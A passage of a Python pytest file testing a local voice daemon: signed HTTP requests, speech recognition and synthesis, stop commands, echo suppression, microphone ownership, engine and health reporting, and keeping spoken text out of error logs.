            audio=np.ones(1600, dtype=np.float32), duration_ms=1000, voiced_ms=1000, peak=0.2
        ),
    )
    server = http_api.make_server(svc, 0)
    port = server.server_address[1]
    instance = server.RequestHandlerClass.instance
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    base = f"http://127.0.0.1:{port}"

    def post(path, body):
        data = json.dumps(body).encode("utf-8")
        nonce = secrets.token_hex(32)
        proof = sign("request", port, instance, nonce, "POST", path, body=data)
        headers = {"X-Voice-Nonce": nonce, "X-Voice-Proof": proof, "Content-Type": "application/json"}
        req = urllib.request.Request(base + path, data=data, headers=headers, method="POST")
        try:
            with urllib.request.urlopen(req, timeout=5) as response:
                return response.status, json.loads(response.read().decode("utf-8"))
        except urllib.error.HTTPError as exc:
            return exc.code, json.loads(exc.read().decode("utf-8"))

    owner = {"clientId": "client-a", "generation": 1}
    try:
        for value in (4999, 60001, "20000", True, 20000.5):
            status, payload = post("/listen", {**owner, "start_timeout_ms": value})
            assert status == 400 and "start_timeout_ms" in payload["error"], (value, payload)
        for value in (5000, 60000):
            status, payload = post("/listen", {**owner, "start_timeout_ms": value})
            assert status == 200 and payload["text"] == "hello", (value, payload)
    finally:
        server.shutdown()
        server.server_close()
        thread.join(timeout=5)


def test_service_match_rejects_non_string_transcript(monkeypatch):
    svc = make_service(monkeypatch)
    options = [{"label": "Always allow", "value": "always"}]
    with pytest.raises(ValueError, match="transcript must be a string"):
        svc.match({"mode": "option", "transcript": ["always"], "options": options})
    with pytest.raises(ValueError, match="transcript must be a string"):
        svc.match({"mode": "confirm", "transcript": 1})


def test_service_match_exact_mode(monkeypatch):
    svc = make_service(monkeypatch)
    option = {"label": "Retour", "value": "back", "aliases": ["retour"]}
    assert svc.match({"mode": "exact", "transcript": "Retour, s'il vous plaît.", "options": [option]}) == {
        "mode": "exact",
        "matched": option,
    }
    assert (
        svc.match(
            {"mode": "exact", "transcript": "non", "options": [{"label": "Annuler", "value": "cancel", "aliases": []}]}
        )["matched"]
        is None
    )


def test_devices_report_effective_setup(monkeypatch):
    svc = make_service(monkeypatch)
    monkeypatch.setattr(service_mod.audio_io, "list_devices", lambda: {"inputs": [], "outputs": []})
    assert svc.devices()["effectiveSetup"] == "headphones"
    svc.config["audioSetup"] = "speakers"
    assert svc.devices()["effectiveSetup"] == "speakers"


def test_second_daemon_cannot_share_the_port(monkeypatch):
    first = http_api.make_server(make_service(monkeypatch), 0)
    try:
        with pytest.raises(OSError):
            http_api.make_server(make_service(monkeypatch), first.server_address[1])
    finally:
        first.server_close()


LONG_ANSWER = (
    "First sentence is here and it is long enough to fill the first chunk. "
    "Second sentence follows with more words to read aloud. Third sentence closes the answer."
)


def test_next_chunk_is_synthesized_while_the_current_one_plays(monkeypatch):
    svc = make_service(monkeypatch)
    second_started = threading.Event()

    class SlowTts(FakeTts):
        def synthesize(self, text, language=None, voice=None, speed=None):
            number = len(self.calls)
            result = super().synthesize(text, language, voice, speed)
            if number == 1:
                second_started.set()
            return result

    svc.tts = SlowTts()

    def fake_play(samples, sr, cfg, hush, log, *, on_fallback=None):
        # The second chunk is made while the first one plays.
        assert second_started.wait(2)
        return {"device": "Speakers Test", "fallback": False, "warning": None, "blocks": 1}

    monkeypatch.setattr(service_mod.audio_io, "play_audio", fake_play)
    result = svc.speak(LONG_ANSWER)
    assert result["chunks"] == 2
    assert result["spoken_chunks"] == 2
    assert "error" not in result


def test_hush_during_the_first_chunk_plays_no_second_chunk(monkeypatch):
    svc = make_service(monkeypatch)
    played = []

    def fake_play(samples, sr, cfg, hush, log, *, on_fallback=None):
        played.append(1)
        svc.hush({"clientId": "internal", "generation": 1})
        return {"device": "Speakers Test", "fallback": False, "warning": None, "blocks": 1}

    monkeypatch.setattr(service_mod.audio_io, "play_audio", fake_play)
    result = svc.speak(LONG_ANSWER)
    assert result["chunks"] == 2
    assert played == [1]
    assert result["spoken_chunks"] == 1
    assert result["interrupted"] is True


def test_stuck_stop_watcher_closes_capture_and_marks_daemon_stopping(monkeypatch):
    svc = make_service(monkeypatch)
    blocked = threading.Event()

    def stuck_watch(*_args, **_kwargs):
        blocked.wait(5)

    class Stream:
        closed = False

        def close(self):
            self.closed = True

    stream = Stream()
    monkeypatch.setattr(svc, "_watch_for_stop", stuck_watch)
    try:
        with pytest.raises(RuntimeError, match="stop watcher did not exit"):
            with svc._stop_watch({"silenceMs": 400}, True, stream):
                pass
        assert stream.closed is True
        assert svc.stopping is True
        assert "restart the daemon" in svc.last_error
    finally:
        blocked.set()


def _slow_stop_watch(monkeypatch, text, delay, started, finished=None, release=None):
    svc = make_service(monkeypatch)
    svc.config.update({"stopWhileSpeaking": True, "audioSetup": "headphones"})

    def fake_record(cfg, cancel, log, external_stream=None):
        return CaptureResult(audio=np.ones(1600, dtype=np.float32), duration_ms=900, voiced_ms=400, peak=0.2)

    def fake_transcribe(audio, languages=None):
        started.set()
        if release is not None:
            release.wait(5)
        elif delay:
            time.sleep(delay)
        if finished is not None:
            finished.set()
        return stt_result(text, {"language": "en"})

    def fake_play(samples, sr, cfg, hush, log, *, on_fallback=None):
        assert started.wait(2)
        return {"device": "Headphones Test", "fallback": False, "warning": None, "blocks": 1}

    monkeypatch.setattr(service_mod.audio_io, "record_utterance", fake_record)
    monkeypatch.setattr(service_mod.audio_io, "play_audio", fake_play)
    monkeypatch.setattr(svc.stt, "transcribe", fake_transcribe)
    return svc


def test_stop_watch_transcription_after_playback_keeps_daemon_running(monkeypatch):
    started = threading.Event()
    svc = _slow_stop_watch(monkeypatch, "hello", 0.6, started)
    result = svc.speak("Hello there.", owner={"clientId": "a", "generation": 1}, watch_stop=True)
    assert "error" not in result
    assert result["chunks"] >= 1
    assert result["interrupted"] is False
    assert "command" not in result
    assert svc.stopping is False
    assert svc.claim({"clientId": "a", "generation": 2})["claimed"] is True


def test_stop_watch_late_transcription_still_reports_stop_command(monkeypatch):
    started = threading.Event()
    svc = _slow_stop_watch(monkeypatch, "Stop.", 0.6, started)
    result = svc.speak("Hello there.", owner={"clientId": "a", "generation": 1}, watch_stop=True)
    assert result["command"] == "stop"
    assert svc.stopping is False


def test_stop_watch_abandons_a_transcription_that_outlasts_the_grace_time(monkeypatch):
    started = threading.Event()
    finished = threading.Event()
    release = threading.Event()
    svc = _slow_stop_watch(monkeypatch, "Stop.", 0, started, finished, release)
    monkeypatch.setattr(service_mod, "STOP_WATCH_TRANSCRIBE_SECONDS", 0.05, raising=False)
    try:
        result = svc.speak("Hello there.", owner={"clientId": "a", "generation": 1}, watch_stop=True)
        assert "error" not in result
        assert "command" not in result
        assert svc.stopping is False
        assert svc.hush_event.is_set() is False
        release.set()
        assert finished.wait(2)
        deadline = time.monotonic() + 2
        while [t for t in threading.enumerate() if t.name == "voice-stop-watch"] and time.monotonic() < deadline:
            time.sleep(0.01)
        time.sleep(0.05)
        assert svc.hush_event.is_set() is False
    finally:
        release.set()


def test_release_during_playback_does_not_restore_echo_state(monkeypatch):
    svc = make_service(monkeypatch)
    owner = {"clientId": "client-a", "generation": 1}

    def fake_play(samples, sr, cfg, hush, log, *, on_fallback=None):
        assert svc.release(owner)["released"] is True
        return {"device": "Speakers Test", "fallback": False, "warning": None, "blocks": 1}

    monkeypatch.setattr(service_mod.audio_io, "play_audio", fake_play)
    svc.speak("The old answer must not restore echo state.", language="en", owner=owner)
    assert svc._last_spoken_text is None


def test_listen_drops_the_daemons_own_voice_but_keeps_answers(monkeypatch):
    spoken = "The tests pass and the build is green."
    svc = make_service(monkeypatch)
    monkeypatch.setattr(service_mod.audio_io, "play_audio", lambda *_args, **_kwargs: {"device": "Speakers Test"})
    monkeypatch.setattr(
        service_mod.audio_io,
        "record_utterance",
        lambda cfg, cancel, log: CaptureResult(
            audio=np.ones(32000, dtype=np.float32), duration_ms=2000, voiced_ms=1000, peak=0.2
        ),
    )
    heard_text = {"value": spoken}

    def transcribe(audio, languages=None):
        return stt_result(heard_text["value"], {"language": "en"})

    monkeypatch.setattr(svc.stt, "transcribe", transcribe)
    owner = {"clientId": "a", "generation": 1}
    svc.speak(spoken, language="en", owner=owner)
    assert svc._last_spoken_text == spoken
    echo = svc.listen(owner)
    assert (echo["text"], echo["dropped"]) == ("", "echo")

    # The same words ten seconds later are a person, not the daemon's echo.
    svc._playback_ended_at = time.monotonic() - 10.0
    later = svc.listen(owner)
    assert (later["text"], later["dropped"]) == (spoken, None)

    # Short replies are never taken for the daemon's own voice.
    for reply in ("Deny", "Oui", "Allow once"):
        svc.speak(spoken, language="en", owner=owner)
        heard_text["value"] = reply
        kept = svc.listen(owner)
        assert kept["text"] == reply, reply

    # Release and close clear the stored text.
    svc.speak(spoken, language="en", owner=owner)
    assert svc.release(owner)["released"] is True
    assert svc._last_spoken_text is None
    owner = {"clientId": "a", "generation": 2}
    svc.speak(spoken, language="en", owner=owner)
    svc.close(timeout=0.1)
    assert svc._last_spoken_text is None


def test_new_devices_are_rescanned_before_capture(monkeypatch):
    svc = make_service(monkeypatch)
    events = []
    monkeypatch.setattr(service_mod.audio_io, "rescan_devices", lambda: events.append("rescan"), raising=False)
    monkeypatch.setattr(
        service_mod.audio_io,
        "record_utterance",
        lambda cfg, cancel, log: events.append("capture") or CaptureResult(cancelled=True, reason="cancelled"),
    )
    svc.listen({"clientId": "a", "generation": 1})
    assert events == ["rescan", "capture"]


def test_device_picker_never_rescans_while_speaking(monkeypatch):
    svc = make_service(monkeypatch)
    rescans = []
    monkeypatch.setattr(service_mod.audio_io, "rescan_devices", lambda: rescans.append(1), raising=False)
    monkeypatch.setattr(service_mod.audio_io, "list_devices", lambda: {"inputs": [], "outputs": []})
    speaking, finish = threading.Event(), threading.Event()

    def fake_play(*args, **kwargs):
        speaking.set()
        finish.wait(3)
        return {"device": "x", "fallback": False, "warning": None, "blocks": 1}

    monkeypatch.setattr(service_mod.audio_io, "play_audio", fake_play)
    thread = threading.Thread(target=svc.speak, args=("Bonjour.",))
    thread.start()
    try:
        assert speaking.wait(2)
        # speak() rescans when it is admitted. The picker must not rescan while it plays.
        rescans.clear()
        svc.devices()
        assert rescans == []
    finally:
        finish.set()
        thread.join(timeout=3)
    svc.devices()
    assert rescans == [1]


def test_rescan_failure_does_not_block_capture(monkeypatch):
    svc = make_service(monkeypatch)

    def broken():
        raise RuntimeError("portaudio failed")

    monkeypatch.setattr(service_mod.audio_io, "rescan_devices", broken, raising=False)
    monkeypatch.setattr(
        service_mod.audio_io,
        "record_utterance",
        lambda cfg, cancel, log: CaptureResult(cancelled=True, reason="cancelled"),
    )
    assert svc.listen({"clientId": "a", "generation": 1})["cancelled"] is True


def test_a_late_request_after_release_never_opens_the_microphone(monkeypatch):
    svc = make_service(monkeypatch)
    opened = []
    monkeypatch.setattr(
        service_mod.audio_io,
        "record_utterance",
        lambda cfg, cancel, log: opened.append(1) or CaptureResult(reason="no_speech_timeout"),
    )
    owner = {"clientId": "a", "generation": 3}
    svc.claim(owner)
    assert svc.release(owner)["released"] is True
    for call in (lambda: svc.listen(owner), lambda: svc.speak("Bonjour.", owner=owner)):
        with pytest.raises(service_mod.ConflictError) as error:
            call()
        assert error.value.code == "released"
    assert opened == []
    assert svc.voice_owner is None
    # A newer run works, and an explicit claim always starts again.
    svc.listen({"clientId": "a", "generation": 4})
    svc.release({"clientId": "a", "generation": 4})
    svc.claim({"clientId": "a", "generation": 1})
    svc.listen({"clientId": "a", "generation": 1})
    assert opened == [1, 1]


def test_a_second_window_can_take_voice_while_models_load(monkeypatch):
    svc = make_service(monkeypatch)
    svc.stt_finished.clear()
    svc.stt_ready.clear()
    opened = []
    monkeypatch.setattr(
        service_mod.audio_io,
        "record_utterance",
        lambda *args: opened.append(1) or CaptureResult(cancelled=True, reason="cancelled"),
    )
    first = {"clientId": "a", "generation": 1}
    second = {"clientId": "b", "generation": 1}
    result = {}
    thread = threading.Thread(target=lambda: result.setdefault("heard", svc.listen(first)), daemon=True)
    thread.start()
    deadline = time.monotonic() + 2
    while not svc.listening and time.monotonic() < deadline:
        time.sleep(0.005)
    assert svc.listening
    started = time.monotonic()
    try:
        claimed = svc.claim(second)
    finally:
        svc.stt_finished.set()
        svc.stt_ready.set()
        thread.join(timeout=3)
    elapsed = time.monotonic() - started
    assert claimed["claimed"] is True and claimed["took_over"] is True
    assert elapsed < 3.0
    assert result["heard"]["cancelled"] is True and result["heard"].get("taken_over") is True
    assert opened == []


def test_token_reader_waits_for_a_file_that_is_still_being_written():
    from daemon.auth import ensure_token

    path = token_path()
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text("", encoding="ascii")
    token = "t" * 43
    timer = threading.Timer(0.1, lambda: path.write_text(token + "\n", encoding="ascii"))
    timer.start()
    try:
        assert ensure_token() == token
    finally:
        timer.join()


@pytest.mark.parametrize(
    ("text", "command", "explicit"),
    [("Arrête le mode vocal.", "stop", True), ("Stop.", "stop", False), ("Stop the server.", "", False)],
)
def test_listen_reports_a_spoken_stop_command(monkeypatch, text, command, explicit):
    svc = make_service(monkeypatch)
    monkeypatch.setattr(
        service_mod.audio_io,
        "record_utterance",
        lambda cfg, cancel, log: CaptureResult(
            audio=np.ones(1600, dtype=np.float32), duration_ms=2000, voiced_ms=1000, peak=0.2
        ),
    )
    monkeypatch.setattr(svc.stt, "transcribe", lambda audio, languages=None: stt_result(text, {"language": "fr"}))
    heard = svc.listen({"clientId": "a", "generation": 1})
    assert (heard["text"], heard["command"], heard["command_explicit"]) == (text, command, explicit)


@pytest.mark.parametrize(
    ("text", "lowest", "uncertain"),
    [
        ("Lance les tests.", 0.05, True),
        ("Lance les tests.", 0.8, False),
        ("Lance les tests.", None, True),
        ("Lance les tests.", float("nan"), True),
        ("Lance les tests.", float("inf"), True),
        ("Stop.", 0.05, False),
    ],
)
def test_listen_flags_a_transcript_with_a_guessed_word(monkeypatch, text, lowest, uncertain):
    svc = make_service(monkeypatch)
    monkeypatch.setattr(
        service_mod.audio_io,
        "record_utterance",
        lambda cfg, cancel, log: CaptureResult(
            audio=np.ones(1600, dtype=np.float32), duration_ms=2000, voiced_ms=1000, peak=0.2
        ),
    )
    info = {"language": "fr", "min_word_probability": lowest}
    monkeypatch.setattr(svc.stt, "transcribe", lambda audio, languages=None: stt_result(text, info))
    assert svc.listen({"clientId": "a", "generation": 1})["uncertain"] is uncertain


def test_listen_uses_spoken_languages_and_engine_required_readback(monkeypatch):
    svc = make_service(monkeypatch)
    svc.config["languages"] = ["fr", "en"]
    svc.config["spokenLanguages"] = ["en"]
    seen = {}

    def transcribe(audio, languages=None):
        seen["languages"] = languages
        return stt_result("Lance les tests.", {"language": "en", "min_word_probability": 0.99})

    class ReadbackStt(FakeStt):
        def capabilities(self):
            from daemon.stt.types import SttCapabilities

            return SttCapabilities(False, True, False, ("cpu",), requires_readback=True)

    svc.stt = ReadbackStt()
    monkeypatch.setattr(svc.stt, "transcribe", transcribe)
    monkeypatch.setattr(
        service_mod.audio_io,
        "record_utterance",
        lambda cfg, cancel, log: CaptureResult(
            audio=np.ones(1600, dtype=np.float32), duration_ms=2000, voiced_ms=1000, peak=0.2
        ),
    )
    heard = svc.listen({"clientId": "a", "generation": 1})
    assert seen["languages"] == ["en"]
    assert heard["uncertain"] is True


@pytest.mark.parametrize(
    ("language", "lowest", "uncertain"),
    [
        ("fr", 0.34, True),
        ("fr", 0.35, False),
        ("en", 0.49, True),
        ("en", 0.50, False),
        ("en", 0.8, False),
    ],
)
def test_listen_uses_language_specific_confidence_threshold(monkeypatch, language, lowest, uncertain):
    svc = make_service(monkeypatch)

    class ThresholdStt(FakeStt):
        def capabilities(self):
            from daemon.stt.types import SttCapabilities

            return SttCapabilities(
                True,
                True,
                False,
                ("cpu",),
                confidence_threshold=0.45,
                confidence_thresholds={"fr": 0.35, "en": 0.50},
            )

    svc.stt = ThresholdStt()
    monkeypatch.setattr(
        svc.stt,
        "transcribe",
        lambda audio, languages=None: stt_result(
            "Lance les tests.", {"language": language, "min_word_probability": lowest}
        ),
    )
    monkeypatch.setattr(
        service_mod.audio_io,
        "record_utterance",
        lambda cfg, cancel, log: CaptureResult(
            audio=np.ones(1600, dtype=np.float32), duration_ms=2000, voiced_ms=1000, peak=0.2
        ),
    )
    assert svc.listen({"clientId": "a", "generation": 1})["uncertain"] is uncertain


def test_engines_response_comes_from_catalogue_without_waiting_for_models(monkeypatch):
    svc = make_service(monkeypatch)

    def no_wait(*args, **kwargs):
        raise AssertionError("engines must not wait for models")

    monkeypatch.setattr(svc, "wait_tts", no_wait)
    monkeypatch.setattr(svc, "wait_stt", no_wait)
    monkeypatch.setattr(service_mod, "installed_engines", lambda config=None: ("phonon",))
    monkeypatch.setattr(service_mod, "installed_tts_engines", lambda config=None: ("phonon",))
    payload = svc.engines()
    assert payload["stt"]["active"] == "phonon"
    assert payload["stt"]["configured"] == "phonon"
    assert payload["tts"]["active"] == "phonon"
    assert payload["tts"]["configured"] == "phonon"
    stt = {engine["id"]: engine for engine in payload["stt"]["engines"]}
    assert set(stt) == set(catalog.STT_ENGINES)
    assert stt["phonon"]["installed"] is True
    assert stt["whisper"]["installed"] is False
    assert stt["phonon"]["label"] == "Phonon"
    assert stt["phonon"]["ask"]["fr"].startswith("Phonon")
    assert stt["phonon"]["help"]["en"].startswith("Phonon")
    assert stt["phonon"]["recap"]["fr"]
    assert stt["phonon"]["option"]["en"]
    assert stt["phonon"]["aliases"]["fr"][0] == "phonon"
    tts = {engine["id"]: engine for engine in payload["tts"]["engines"]}
    assert set(tts) == set(catalog.TTS_ENGINES)
    assert [engine["id"] for engine in payload["tts"]["engines"]] == list(catalog.TTS_ENGINES)
    assert tts["phonon"]["installed"] is True
    assert tts["phonon"]["licence"] == "CC BY-NC 4.0"
    settings = {item["key"]: item for item in payload["settings"]}
    model = settings["phononModel"]
    assert model["component"] == "tts"
    assert model["engine"] == "phonon"
    assert model["startupOnly"] is False
    assert model["language"] is None
    assert settings["phononVoiceFr"]["language"] == "fr"
    assert settings["phononVoiceEn"]["language"] == "en"
    assert settings["sttDevice"]["language"] is None
    assert model["label"] == {"fr": "modèle vocal", "en": "Speech model"}
    assert model["hint"]["en"] == (
        "Dedicated loads one model per language. Multilingual uses one model for French and English. "
        "Default: Dedicated."
    )
    assert {
        "value": "dedicated",
        "label": {"fr": "Dédié par langue", "en": "Dedicated per language"},
    } in model["choices"]
    assert settings["sttDevice"]["component"] == "stt"
    assert settings["sttDevice"]["startupOnly"] is True
    assert settings["phononVoiceFr"]["component"] == "tts"
    assert settings["phononVoiceFr"]["hint"] == {}
    text = json.dumps(payload, ensure_ascii=False)
    for hidden in ("safetensors", "sha256", "phonon-voices", ".onnx", "models/"):
        assert hidden not in text


def test_engines_reports_tts_installed_from_the_registry(monkeypatch):
    svc = make_service(monkeypatch)
    monkeypatch.setattr(service_mod, "installed_engines", lambda config=None: ("phonon",))
    monkeypatch.setattr(service_mod, "installed_tts_engines", lambda config=None: ("phonon",))
    assert next(engine for engine in svc.engines()["tts"]["engines"] if engine["id"] == "phonon")["installed"] is True
    seen = []

    def missing(config=None):
        seen.append(dict(config or {}))
        return ()

    monkeypatch.setattr(service_mod, "installed_tts_engines", missing)
    assert next(engine for engine in svc.engines()["tts"]["engines"] if engine["id"] == "phonon")["installed"] is False
    assert seen and seen[0].get("languages") == ["fr", "en"]


def test_engines_configured_reads_the_config_file_and_falls_back_to_active(monkeypatch):
    svc = make_service(monkeypatch)
    monkeypatch.setattr(service_mod, "installed_engines", lambda config=None: ("phonon",))
    config_path().write_text(json.dumps({"sttEngine": "whisper", "ttsEngine": "phonon"}), encoding="utf-8")
    payload = svc.engines()
    assert payload["stt"]["active"] == "phonon"
    assert payload["stt"]["configured"] == "whisper"
    assert payload["tts"]["active"] == "phonon"
    assert payload["tts"]["configured"] == "phonon"
    config_path().write_text("{bad json", encoding="utf-8")
    svc.config["sttEngine"] = "whisper"
    fallback = svc.engines()
    assert fallback["stt"]["active"] == "whisper"
    assert fallback["stt"]["configured"] == "whisper"
    assert fallback["tts"]["configured"] == "phonon"


def test_health_reports_stt_engine_and_language_source(monkeypatch):
    svc = make_service(monkeypatch)
    svc.config["sttEngine"] = "phonon"
    svc.config["spokenLanguages"] = ["fr", "en"]

    class DescribedStt(FakeStt):
        def describe(self):
            return {
                "engine": "phonon",
                "model": "phonon-2.5",
                "device": "cpu",
                "compute": "fp32",
                "language_id": "tinylid",
            }

    svc.stt = DescribedStt()
    monkeypatch.setattr(service_mod, "installed_engines", lambda config=None: ("phonon", "whisper"))
    health = svc.health()
    assert health["stt_engine"] == "phonon"
    assert health["stt_language_id"] == "tinylid"
    assert health["stt_model"] == "phonon-2.5"
    assert health["stt_engines"] == ["phonon", "whisper"]


def test_health_reports_tts_device_and_warning_from_the_adapter(monkeypatch):
    from daemon import tts as tts_mod

    svc = make_service(monkeypatch)

    class CudaSynth:
        def __init__(self, config, log):
            pass

        def load(self):
            pass

        def reconfigure(self, config):
            pass

        def synthesize(self, text, *, language, voice):
            raise AssertionError("unused")

        def describe(self):
            return {
                "engine": "phonon",
                "mode": "gpu",
                "device": "cuda",
                "compute": "float16",
                "warning": "CUDA load failed",
            }

        def close(self):
            pass

    monkeypatch.setitem(
        tts_mod._SYNTHESIZERS,
        "phonon",
        tts_mod.SynthesizerEntry(CudaSynth, lambda config: True),
    )
    runtime = tts_mod.TtsRuntime(normalize_config({"languages": ["fr"], "speed": 1.0}), lambda _: None)
    svc.tts = runtime
    try:
        health = svc.health()
        assert health["tts_device"] == "cuda"
        assert health["tts_warning"] == "CUDA load failed"
    finally:
        runtime.close()


def test_health_reports_tts_engine_and_device_from_snapshots(monkeypatch):
    from daemon.inference_worker import IsolatedRuntime

    svc = make_service(monkeypatch)
    tts = IsolatedRuntime(
        "tests.worker_children:FakeWorkerRuntime",
        (),
        {"describe": {"engine": "phonon", "mode": "dedicated", "languages": ["fr", "en"]}},
        lambda _: None,
        timeout=5.0,
        load_timeout=10.0,
    )
    stt = IsolatedRuntime(
        "tests.worker_children:FakeWorkerRuntime",
        (),
        {
            "describe": {
                "engine": "phonon",
                "model": "phonon-2.5",
                "device": "cuda",
                "compute": "fp32",
                "warning": "CUDA load failed",
                "language_id": "tinylid",
            }
        },
        lambda _: None,
        timeout=5.0,
        load_timeout=10.0,
    )
    try:
        tts.load()
        stt.load()
        svc.tts = tts
        svc.stt = stt
        monkeypatch.setattr(service_mod, "installed_engines", lambda config=None: ("phonon",))
        health = svc.health()
        assert health["tts_engine"] == "phonon"
        assert health["stt_device"] == "cuda"
        assert health["stt_compute"] == "fp32"
        assert health["stt_warning"] == "CUDA load failed"
    finally:
        tts.close()
        stt.close()


def test_isolated_stt_reports_stt_engine_before_and_after_a_failed_load(monkeypatch):
    from daemon.inference_worker import IsolatedSttRuntime

    class FailingStt(IsolatedSttRuntime):
        FACTORY = "tests.worker_children:FailingLoadRuntime"

    cfg = normalize_config({"sttEngine": "whisper", "ttsEngine": "phonon"})
    proxy = FailingStt(cfg, lambda _: None)
    svc = make_service(monkeypatch)
    monkeypatch.setattr(service_mod, "installed_engines", lambda config=None: ("phonon", "whisper"))
    try:
        assert proxy.engine == "whisper"
        svc.stt = proxy
        assert svc.health()["stt_engine"] == "whisper"
        with pytest.raises(RuntimeError, match="load failed"):
            proxy.load()
        assert proxy.engine == "whisper"
        assert svc.health()["stt_engine"] == "whisper"
    finally:
        proxy.close()


def test_isolated_fake_stt_without_word_confidence_makes_transcript_uncertain(monkeypatch):
    from daemon.inference_worker import IsolatedSttRuntime

    class FakeStt(IsolatedSttRuntime):
        FACTORY = "tests.worker_children:FakeSttWorkerRuntime"

    cfg = normalize_config({"sttEngine": "whisper"})
    cfg["describe"] = {
        "engine": "fake",
        "model": "fake-1",
        "device": "cpu",
        "compute": "fake",
        "warning": None,
        "language_id": "none",
        "has_language_id": True,
        "has_word_confidence": False,
        "needs_gpu": False,
        "supported_devices": ["cpu"],
        "requires_readback": False,
        "confidence_threshold": 0.1,
        "confidence_thresholds": {"en": 0.1},
    }
    stt = FakeStt(cfg, lambda _: None)
    svc = make_service(monkeypatch)
    try:
        stt.load()
        caps = stt.capabilities()
        assert caps.has_word_confidence is False
        assert caps.requires_readback is False
        svc.stt = stt
        svc.stt_ready.set()
        svc.stt_finished.set()
        monkeypatch.setattr(
            service_mod.audio_io,
            "record_utterance",
            lambda cfg, cancel, log: CaptureResult(
                audio=np.ones(1600, dtype=np.float32), duration_ms=900, voiced_ms=400, peak=0.2
            ),
        )
        result = svc.listen({"clientId": "a", "generation": 1})
        assert result["text"] == "hello"
        assert result["uncertain"] is True
    finally:
        stt.close()


def test_isolated_stt_metadata_comes_from_the_child_snapshot():
    from daemon.inference_worker import IsolatedSttRuntime

    class FakeIsolated(IsolatedSttRuntime):
        FACTORY = "tests.worker_children:FakeWorkerRuntime"

    cfg = normalize_config({"sttEngine": "whisper"})
    cfg["describe"] = {
        "engine": "whisper",
        "model": "large-v3-turbo",
        "device": "cuda",
        "compute": "float16",
        "warning": "CUDA load failed: test",
        "language_id": "engine",
        "has_language_id": True,
        "has_word_confidence": True,
        "needs_gpu": False,
        "supported_devices": ["auto", "cuda", "cpu"],
        "requires_readback": False,
        "confidence_threshold": 0.15,
        "confidence_thresholds": {"fr": 0.45, "en": 0.40},
    }
    runtime = FakeIsolated(cfg, lambda _: None)
    try:
        runtime.load()
        assert runtime.device == "cuda"
        assert runtime.compute_type == "float16"
        assert runtime.warning == "CUDA load failed: test"
        assert runtime.describe()["device"] == "cuda"
    finally:
        runtime.close()


def test_speak_never_reports_verbatim_when_tts_stalls_twice(monkeypatch):
    from daemon import tts as tts_mod
    from daemon.tts.types import SynthesisResult

    svc = make_service(monkeypatch)
    runtime = tts_mod.TtsRuntime(normalize_config({"languages": ["fr"], "speed": 1.0}), lambda _: None)
    runtime.engine = runtime.engine_name
    calls = []

    def stall_synth(text, *, language, voice):
        calls.append(text)
        return SynthesisResult(samples=np.zeros(24000 * 3, dtype=np.float32), sample_rate=24000)

    monkeypatch.setattr(runtime.synthesizer, "synthesize", stall_synth)
    svc.tts = runtime
    played = []
    monkeypatch.setattr(
        service_mod.audio_io,
        "play_audio",
        lambda *args, **kwargs: played.append(1),
    )
    result = svc.speak("Phrase secrète.", language="fr", owner={"clientId": "a", "generation": 1})
    assert result["error"]
    assert result["verbatim"] is False
    assert len(calls) == 2
    assert played == []


def test_speak_error_does_not_keep_the_spoken_text_in_errors_or_logs(monkeypatch):
    from daemon import tts as tts_mod

    svc = make_service(monkeypatch)
    records = []
    handler = logging.Handler()
    handler.emit = lambda record: records.append(record.getMessage())
    svc.logger.addHandler(handler)
    runtime_logs = []
    runtime = tts_mod.TtsRuntime(normalize_config({"languages": ["fr"], "speed": 1.0}), runtime_logs.append)
    runtime.engine = runtime.engine_name
    secret = "Phrase secrète."

    def leaky_synth(text, *, language, voice):
        raise ValueError("cannot tokenize: " + text)

    monkeypatch.setattr(runtime.synthesizer, "synthesize", leaky_synth)
    svc.tts = runtime
    result = svc.speak(secret, language="fr", owner={"clientId": "a", "generation": 1})
    logs = "\n".join(records + runtime_logs)
    assert "ValueError" in result["error"]
    assert secret not in result["error"]
    assert "ValueError" in (svc.last_error or "")
    assert secret not in (svc.last_error or "")
    assert secret not in logs
    assert "ValueError" in logs


def test_tts_runtime_keeps_a_runtime_error_that_does_not_share_the_text(monkeypatch):
    from daemon import tts as tts_mod

    svc = make_service(monkeypatch)
    runtime = tts_mod.TtsRuntime(normalize_config({"languages": ["fr"], "speed": 1.0}), lambda _: None)
    runtime.engine = runtime.engine_name

    def failing_synth(text, *, language, voice):
        raise RuntimeError("fake synth failed")

    monkeypatch.setattr(runtime.synthesizer, "synthesize", failing_synth)
    svc.tts = runtime
    result = svc.speak("Bonjour.", language="fr", owner={"clientId": "a", "generation": 1})
    assert result.get("error") == "fake synth failed"
    assert svc.last_error == "fake synth failed"


def test_tts_runtime_keeps_inference_worker_error_fatal_when_the_text_shares_a_word(monkeypatch):
    from daemon import tts as tts_mod
    from daemon.errors import InferenceWorkerError

    runtime = tts_mod.TtsRuntime(normalize_config({"languages": ["fr"], "speed": 1.0}), lambda _: None)
    runtime.engine = runtime.engine_name

    def lost_worker(text, *, language, voice):
        raise InferenceWorkerError("worker lost")

    monkeypatch.setattr(runtime.synthesizer, "synthesize", lost_worker)
    with pytest.raises(InferenceWorkerError, match="worker lost"):
        runtime.synthesize("worker", language="fr", voice="noemie")


def test_missing_model_file_error_keeps_its_path_and_install_instruction(monkeypatch):
    from daemon import tts as tts_mod

    svc = make_service(monkeypatch)
    runtime = tts_mod.TtsRuntime(normalize_config({"languages": ["fr"], "speed": 1.0}), lambda _: None)
    runtime.engine = runtime.engine_name

    def missing_model(text, *, language, voice):
        raise FileNotFoundError("Acme voice file is missing: C:/models/acme_fr.bin. Run scripts/install.ps1.")

    monkeypatch.setattr(runtime.synthesizer, "synthesize", missing_model)
    svc.tts = runtime
    result = svc.speak("Bonjour.", language="fr", owner={"clientId": "a", "generation": 1})
    assert "C:/models/acme_fr.bin" in result["error"]
    assert "scripts/install.ps1" in result["error"]


def test_speak_marks_fatal_only_for_a_lost_worker(monkeypatch):
    from daemon.errors import InferenceOperationError, InferenceWorkerError

    svc = make_service(monkeypatch)
    monkeypatch.setattr(
        service_mod.audio_io,
        "play_audio",
        lambda *args, **kwargs: {"device": "Speakers Test", "fallback": False, "warning": None},
    )

    def fail_with(exc):
        def synth(*args, **kwargs):
            raise exc

        svc.tts.synthesize = synth

    fail_with(InferenceOperationError("one request failed"))
    result = svc.speak("Hello.", owner={"clientId": "a", "generation": 1})
    assert result.get("error") == "one request failed"
    assert "fatal" not in result

    fail_with(InferenceWorkerError("worker lost"))
    result = svc.speak("Hello.", owner={"clientId": "a", "generation": 2})
